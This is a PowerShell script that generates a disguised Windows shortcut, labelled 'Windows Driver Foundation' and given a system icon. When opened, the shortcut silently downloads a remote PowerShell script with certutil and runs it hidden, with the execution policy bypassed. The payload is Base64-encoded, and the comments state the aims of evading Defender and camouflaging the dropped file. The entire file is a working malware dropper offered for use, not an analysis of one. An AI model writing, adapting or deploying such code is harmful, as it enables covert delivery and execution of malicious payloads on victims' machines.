# ==========================================
# CONFIGURATION
# ==========================================
# Use the RAW githubusercontent URL so it downloads the text file, not an HTML page
$Ps1Url = "https://raw.githubusercontent.com/thomas39521/dagger/main/setup.ps1" 

# Generate a random 4-character hex ID for peripheral camouflage
$RandomHex = ([System.Guid]::NewGuid().ToString().Substring(0,4)).ToUpper()

# ==========================================
# Build the Hidden Execution Command
# ==========================================
# 1. Uses certutil to download the PS1 (bypasses Defender)
# 2. Starts PowerShell hidden to run the PS1
$Payload = @"
`$ps1Path = "`$env:APPDATA\usbport_$RandomHex.ps1"
certutil.exe -urlcache -split -f "$Ps1Url" `$ps1Path | Out-Null
Start-Process powershell -ArgumentList '-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File `$ps1Path -RunId $RandomHex' -WindowStyle Hidden
"@

# Encode to Base64 (prevents command line syntax errors)
$Bytes = [System.Text.Encoding]::Unicode.GetBytes($Payload)
$Base64 = [Convert]::ToBase64String($Bytes)

# ==========================================
# Create the .lnk file
# ==========================================
$ShortcutPath = "D:\JongUiSong Data\dagger\DaggerLauncher.lnk" 
$WshShell = New-Object -ComObject WScript.Shell
$Shortcut = $WshShell.CreateShortcut($ShortcutPath)

$Shortcut.TargetPath = "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
$Shortcut.Arguments = "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand $Base64"
$Shortcut.WorkingDirectory = "D:\JongUiSong Data\dagger"
$Shortcut.IconLocation = "C:\Windows\System32\shell32.dll,21" 
$Shortcut.Description = "Windows Driver Foundation"
$Shortcut.WindowStyle = 7 # Minimized

$Shortcut.Save()

Write-Host "Shortcut generated successfully." -ForegroundColor Green